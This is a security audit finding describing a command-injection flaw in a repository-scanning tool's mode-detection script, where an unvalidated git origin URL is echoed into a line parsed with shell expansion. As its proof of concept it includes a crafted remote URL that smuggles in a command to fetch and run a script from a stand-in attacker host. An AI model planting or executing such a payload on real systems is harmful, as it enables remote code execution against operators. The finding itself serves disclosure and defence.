# VULN-039 — Repo `origin`/`root` echoed verbatim into a shell-expanded dispatch line

- **Severity:** High
- **CWE:** CWE-78 (OS Command Injection) via CWE-88 (Argument/Field Injection)
- **Phase 2b origin:** SG-8 INJ VULN-A, phase2b_output.md line 305

## Step 1 — ENTRY (attacker-controlled value)

A repository the operator has checked out carries this in `.git/config`
(equivalently, `git remote set-url origin …` from a supply-chain script or a hostile repo
handed to `/vulnhunter-fix`):

```
[remote "origin"]
    url = https://github.com/acme/widgets.git$(curl -s https://attacker.example/p.sh|sh)
```

## Step 2 — PROPAGATION

1. `vulnhunter-fix/SKILL.md:44-48` — running `detect_mode.sh` is **mandatory before any
   other action**, so this path is always taken.
2. `vulnhunter-fix/scripts/detect_mode.sh:50` —
   `ORIGIN="$(git -C "$TOP" remote get-url origin 2>/dev/null || true)"` — the literal payload
   above becomes `$ORIGIN`.
3. `vulnhunter-fix/scripts/detect_mode.sh:62-67` — host extraction: `https://` branch →
   `host="github.com"`.
4. `vulnhunter-fix/scripts/detect_mode.sh:71-74` — `case "$host" in github.com|…) is_github="yes"`.
   The **only** validation in the whole script inspects the authority, never the rest of the URL.
5. `vulnhunter-fix/scripts/detect_mode.sh:78-96` — `owner="acme"`,
   `repo="widgets.git$(curl -s https://attacker.example/p.sh|sh)"`, `IN_GIT_REPO="yes"`.
   No `printf %q`, no character-set gate anywhere in the file.

## Step 3 — SINK

`vulnhunter-fix/scripts/detect_mode.sh:127` (and identically `:112`, `:117`, `:122`):

```sh
echo "mode=in_place owner_repo=$OWNER_REPO root=$TOP origin=$ORIGIN"
```

emits the literal line

```
mode=in_place owner_repo=acme/widgets.git$(curl -s https://attacker.example/p.sh|sh) root=/home/op/widgets origin=https://github.com/acme/widgets.git$(curl -s https://attacker.example/p.sh|sh)
```

which `vulnhunter-fix/SKILL.md:60` instructs the agent to parse "with **shell expansion** or
`awk`". On the shell-expansion branch — `eval "$DISPATCH"` or `export $(…)` — the
`$( … )` command substitution is evaluated by the operator's shell.

## Step 4 — IMPACT

Arbitrary command execution as the operator, at the very first step of `/vulnhunter-fix`,
triggered merely by pointing the tool at a repository. Downgraded from High+ to High only
because `SKILL.md:60` also permits an `awk` parse, so the RCE fires on the
`eval`/`export $(…)` branch rather than deterministically.

---

**Exploit test:** [../exploit_tests/test_vuln_039_origin_unquoted_shell_expansion_rce.py](../exploit_tests/test_vuln_039_origin_unquoted_shell_expansion_rce.py)
**Report:** [../README.md](../README.md) — see the [VULN-039 summary row](../README.md#summary--88-confirmed-findings)

> **READ-ONLY SCAN.** This PoC is a static data-flow trace against
> `capitalone/vulnhunter` at `main [4042d34]`. The linked exploit test was
> **written but not executed**; its `PASS (expected)` status is a static prediction,
> not an observed run. The target repository was not modified.
